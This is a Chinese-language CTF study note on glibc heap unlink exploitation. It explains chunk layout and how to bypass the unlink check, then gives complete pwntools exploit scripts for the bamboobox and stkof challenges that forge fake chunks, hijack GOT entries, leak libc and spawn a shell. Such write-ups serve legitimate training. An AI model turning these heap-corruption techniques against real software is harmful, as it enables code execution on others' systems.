





# unlink的定义

Unlink 是 glibc 堆管理器在 **释放堆块（free）** 时，为了**合并相邻的空闲块**而执行的操作。攻击者通过**伪造堆块元数据**，欺骗 unlink 过程，实现**任意地址写**。


---

# unlink核心机制

## 堆块结构

```text
+-------------------+
| prev_size (8字节)  |  ← 前一个块的大小（如果前一个块空闲）
+-------------------+
| size (8字节)       |  ← 当前块的大小（低3位为标志位）    偏移 0x08
|   - PREV_INUSE (bit 0)  |  ← 前一个块是否在使用
|   - IS_MMAPPED (bit 1)  |
|   - NON_MAIN_ARENA (bit 2)|
+-------------------+
| fd (8字节)         |  ← 空闲时指向双向链表的前一个   偏移 0x10
+-------------------+
| bk (8字节)         |  ← 空闲时指向双向链表的后一个   偏移 0x18
+-------------------+
| data...            |
+-------------------+
```


## 古老的unlink

```c
unlink:
FD=P->fd
BK=P->bk
FD->bk = BK
BK->fd = FD
```

如果我们篡改FD指向某个地址A，然后FD->bk也就是FD+0x18，FD=A-0x18，那么FD-bk=BK等价于*(A) = BK，令BK=B-0x10，也能修改FD。不过一般用FD任意写

### 实操：假设要在0x601018(free@got)写入0x401234(win_addr)

#### 方法一：利用FD->bk=BK

可通过堆溢出进行修改

```python
target_addr=0x601018
value=0x401234

FD=target_addr-0x18
BK=value

FD->bk(FD+0x18) = BK
```


## 现代unlink

## 检查机制：

P->fd->bk=P
P->bk->fd=P

## 绕过机制

fake_chunk->fd=P->fd    (fake_chunk->fd->bk=P)
fake_chunk->bk=P->bk



---
# 利用思路

## 条件

1. 可进行 UAF 的 chunk；可修改 free 状态下 smallbin，large bin 或是 unsorted bin 的 fd 和 bk 指针
2. 已知位置存在一个指针指向可进行 UAF 的 chunk


## 效果

使 ptr 处，原本指向 UAF chunk 的指针变为 ptr - 0x18


## 思路

设指向可 UAF chunk 的指针的地址为 ptr

1. 修改 fd 为 ptr - 0x18
2. 修改 bk 为 ptr - 0x10
3. 触发 unlink

ptr 处的指针会变为 ptr - 0x18。


内存布局（真实物理内存）：
┌─────────────────────────────────────────────────────────────┐
│ chunk0 (真实 chunk，由 malloc 分配)                        │
├─────────────────────────────────────────────────────────────┤
│ prev_size (chunk0) | size (chunk0) │                      │
├─────────────────────────────────────┤                      │
│  chunk0 的数据区 (0x40 字节)        │                      │
│  ┌─────────────────────────────┐   │                      │
│  │ fake_chunk (假结构)         │   │                      │
│  │ prev_size = 0               │   │                      │
│  │ size = 0x41                 │   │                      │
│  │ fd = ptr - 0x18             │   │                      │
│  │ bk = ptr - 0x10             │   │                      │
│  │ padding...                  │   │                      │
│  └─────────────────────────────┘   │                      │
├─────────────────────────────────────┤                      │
│ chunk1 (真实 chunk)                 │                      │
│ prev_size = 0x40  ← 被我们覆盖      │                      │
│ size = 0x90      ← 被我们覆盖      │                      │
└─────────────────────────────────────────────────────────────┘


---


# HITCON Training Lab11: bamboobox

## 官方标准wp

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from pwn import *
from LibcSearcher import LibcSearcher

context.log_level = 'debug'
context(arch='amd64', os='linux')

r = process('./bamboobox')
elf = ELF('./bamboobox')

def additem(length, name):
    r.recvuntil(b":")
    r.sendline(b"2")
    r.recvuntil(b":")
    r.sendline(str(length).encode())
    r.recvuntil(b":")
    r.send(name)

def change(idx, length, name):
    r.recvuntil(b":")
    r.sendline(b"3")
    r.recvuntil(b":")
    r.sendline(str(idx).encode())
    r.recvuntil(b":")
    r.sendline(str(length).encode())
    r.recvuntil(b":")
    r.send(name)

def remove(idx):
    r.recvuntil(b":")
    r.sendline(b"4")
    r.recvuntil(b":")
    r.sendline(str(idx).encode())

def show():
    r.recvuntil(b":")
    r.sendline(b"1")

# ========== Step 1: 分配堆块 ==========
print("[*] Step 1: Allocating chunks...")
additem(0x40, b"a"*8)   # chunk 0
additem(0x80, b"b"*8)   # chunk 1
additem(0x40, b"c"*8)   # chunk 2

# ========== Step 2: 构造 fake chunk ==========
print("[*] Step 2: Constructing fake chunk...")
ptr = 0x6020c8  # chunk0 指针的存储位置

# 构造 fake chunk
fake_chunk = p64(0)                    # prev_size
fake_chunk += p64(0x41)                # size (0x40 + 0x1, PREV_INUSE=1)
fake_chunk += p64(ptr - 0x18)          # fd
fake_chunk += p64(ptr - 0x10)          # bk
fake_chunk += b"c" * 0x20              # 填充到 chunk0 数据区末尾
fake_chunk += p64(0x40)                # 覆盖 chunk1 的 prev_size
fake_chunk += p64(0x90)                # 覆盖 chunk1 的 size (清除 PREV_INUSE 位)

print("[*] Step 3: Triggering overflow and unlink...")
change(0, 0x80, fake_chunk)
remove(1)  # 触发 unlink

# ========== Step 3: 利用 unlink 后的任意地址写 ==========
print("[*] Step 4: Exploiting arbitrary write...")
# 此时 chunk0 的指针指向 ptr-24 (0x6020b0)
# 构造 payload 将 chunk0 指针改为指向 atoi 的 GOT
atoi_got = elf.got['atoi']
payload = p64(0) * 2 + p64(0x40) + p64(atoi_got)
change(0, 0x80, payload)

# ========== Step 4: 泄露 atoi 地址 ==========
print("[*] Step 5: Leaking atoi address...")
show()
# 接收泄露的地址
r.recvuntil(b"0 : ")
leak_data = r.recvuntil(b":")[:6]  # 接收6个字节
atoi_addr = u64(leak_data.ljust(8, b"\x00"))
print(f"[+] Leaked atoi address: {hex(atoi_addr)}")

# ========== Step 5: 使用 LibcSearcher 确定 libc 版本 ==========
print("[*] Step 6: Searching libc version...")
libc = LibcSearcher('atoi', atoi_addr)

# 获取 libc 基址
libc_base = atoi_addr - libc.dump('atoi')
print(f"[+] libc base: {hex(libc_base)}")

# 获取 system 地址
system_addr = libc_base + libc.dump('system')
print(f"[+] system address: {hex(system_addr)}")

# 获取 /bin/sh 地址
binsh_addr = libc_base + libc.dump('str_bin_sh')
print(f"[+] /bin/sh address: {hex(binsh_addr)}")

# 可选：获取 one_gadget (libc-2.23 常见偏移)
one_gadgets = [0x45216, 0x4526a, 0xf02a4, 0xf1147]
for og in one_gadgets:
    print(f"[+] possible one_gadget: {hex(libc_base + og)}")

# ========== Step 6: 劫持控制流 ==========
print("[*] Step 7: Hijacking control flow...")
# 修改 atoi 的 GOT 为 system
change(0, 0x8, p64(system_addr))

# 触发 system('/bin/sh')
r.recvuntil(b":")
r.sendline(b"/bin/sh\x00")
r.interactive()
```

## 自己修改了一下的wp

```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

def additem(length, name):
    p.recvuntil(b":")
    p.sendline(b"2")
    p.recvuntil(b":")
    p.sendline(str(length).encode())
    p.recvuntil(b":")
    p.send(name)

def change(idx, length, name):
    p.recvuntil(b":")
    p.sendline(b"3")
    p.recvuntil(b":")
    p.sendline(str(idx).encode())
    p.recvuntil(b":")
    p.sendline(str(length).encode())
    p.recvuntil(b":")
    p.send(name)

def remove(idx):
    p.recvuntil(b":")
    p.sendline(b"4")
    p.recvuntil(b":")
    p.sendline(str(idx).encode())

def show():
    p.recvuntil(b":")
    p.sendline(b"1")

itemlist=0x6020C8
additem(0x60, b'fake_chunk')
additem(0x80, b'one')
additem(0x80, b'other')
payload=p64(0)+p64(0x61)+p64(itemlist-0x18)+p64(itemlist-0x10)+b'a'*0x40+p64(0x60)+p64(0x90)
change(0,len(payload),payload)
remove(1)

atoi_got=e.got['atoi']
payload=p64(0)*2+p64(0x0)+p64(atoi_got)
change(0, 0x80, payload)
show()
p.recvuntil(b"0 : ")                     
leak_data = p.recvuntil(b":")[:6]      
atoi_addr = u64(leak_data.ljust(8, b"\x00"))
print(hex(atoi_got))

libc = LibcSearcher('atoi', atoi_addr)   
libc_base = atoi_addr - libc.dump('atoi')
system_addr = libc_base + libc.dump('system')
binsh_addr = libc_base + libc.dump('str_bin_sh')

change(0, 0x8, p64(system_addr)) 
p.recvuntil(b":")
p.sendline(b"/bin/sh\x00")        

p.interactive()
```

## 详细解释：

> [!TIP] 
> 这道题是非常之典型的unlink应用与got劫持

- 先申请三个堆，第一个用于存储fake_chunk，第二个用于删除触发unlink，第三个用于防止堆块合并
- 然后就是伪造chunk，因为题目没开PIE，所以直接引用存储chunk的数组itemlist，然后利用fd和bk的特性，使得

![Pasted image 20260828195325.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828195325.png>)

![Pasted image 20260828195332.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828195332.png>)

![Pasted image 20260828195336.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828195336.png>)

![Pasted image 20260828214035.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828214035.png>)

- 经过调试，可以发现需要先填充0x10的偏移才能正确覆盖到itemlist的首地址

然后后续就是获取atoi的got了

![Pasted image 20260828215156.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828215156.png>)

这里因为打印是从0x6020c8开始的，所以实际上要再加上p64(0)填充偏移才能让show函数正确打印出got值

![Pasted image 20260828215700.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828215700.png>)

![Pasted image 20260828215716.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828215716.png>)

这里泄露的是atoi的地址，根据got寻址，可以发现里面存储的内容正是泄露出来的东西

![Pasted image 20260828215856.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260828215856.png>)

这里可以发现change是从0x6020c8开始写的，所以覆盖atoi got地址的时候可以不用加偏移



---

# 2014 HITCON stkof

## 自己的exp

```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

def add(size):
    p.sendline(b'1')
    p.sendline(str(size).encode())
    p.recvuntil('OK\n')

def edit(index,size,content):
    p.sendline(b'2')
    p.sendline(str(index).encode())
    p.sendline(str(size).encode())
    p.sendline(content)
    p.recvuntil('OK\n')

def dele(index):
    p.sendline(b'3')
    p.sendline(str(index).encode())

array=0x602140+0x10
add(0x100)
add(0x30)
add(0x80)
payload=p64(0)+p64(0x20)+p64(array-0x18)+p64(array-0x10)+p64(0x20)
payload = payload.ljust(0x30,b'a')
payload += p64(0x30)
payload += p64(0x90)
edit(2, len(payload), payload)
dele(3)
p.recvuntil('OK\n')

payload=b'aaaaaaaa'+p64(e.got['free'])+p64(e.got['puts'])+p64(e.got['atoi'])
edit(2, len(payload), payload)
payload=p64(e.plt['puts'])
edit(0, len(payload), payload)
dele(1)
leak = u64(p.recvuntil('\nOK\n', drop=True)[5:].ljust(8,b'\x00'))
print(hex(leak))

libc=LibcSearcher('puts',leak)
base=leak-libc.dump('puts')
print(hex(base))
system_addr=base+libc.dump('system')
binsh=libc.dump('str_bin_sh')+base
print(hex(binsh))

payload=p64(system_addr)
edit(2, len(payload), payload)
p.send(p64(binsh))

p.interactive()
```

## 官方wp

```python
from pwn import *

context.terminal = ['gnome-terminal', '-x', 'sh', '-c']
if args['DEBUG']:
    context.log_level = 'debug'

context.binary = "./stkof"
stkof = ELF('./stkof')

if args['REMOTE']:
    p = remote('127.0.0.1', 7777)
else:
    p = process("./stkof")

log.info('PID: ' + str(proc.pidof(p)[0]))
libc = ELF('./libc.so.6')
head = 0x602140

def alloc(size):
    p.sendline('1')
    p.sendline(str(size))
    p.recvuntil('OK\n')

def edit(idx, size, content):
    p.sendline('2')
    p.sendline(str(idx))
    p.sendline(str(size))
    p.send(content)
    p.recvuntil('OK\n')

def free(idx):
    p.sendline('3')
    p.sendline(str(idx))

def exp():
    alloc(0x100)
    alloc(0x30)
    alloc(0x80)
    payload = p64(0)
    payload += p64(0x20)
    payload += p64(head + 16 - 0x18)
    payload += p64(head + 16 - 0x10)
    payload += p64(0x20)
    payload = payload.ljust(0x30, 'a')
    payload += p64(0x30)
    payload += p64(0x90)
    edit(2, len(payload), payload)
    free(3)
    p.recvuntil('OK\n')
    payload = 'a' * 8 + p64(stkof.got['free']) + p64(stkof.got['puts']) + p64(stkof.got['atoi'])
    edit(2, len(payload), payload)
    payload = p64(stkof.plt['puts'])
    edit(0, len(payload), payload)
    free(1)
    puts_addr = p.recvuntil('\nOK\n', drop=True).ljust(8, '\x00')
    puts_addr = u64(puts_addr)
    log.success('puts addr: ' + hex(puts_addr))
    libc_base = puts_addr - libc.symbols['puts']
    binsh_addr = libc_base + next(libc.search('/bin/sh'))
    system_addr = libc_base + libc.symbols['system']
    log.success('libc base: ' + hex(libc_base))
    log.success('/bin/sh addr: ' + hex(binsh_addr))
    log.success('system addr: ' + hex(system_addr))
    payload = p64(system_addr)
    edit(2, len(payload), payload)
    p.send(p64(binsh_addr))
    p.interactive()

if __name__ == "__main__":
    exp()
```

> [!QUESTION]
> 这里没搞懂为什么第二个chunk必须是0x30, 0x60这些的就不行





# 2016 ZCTF note2

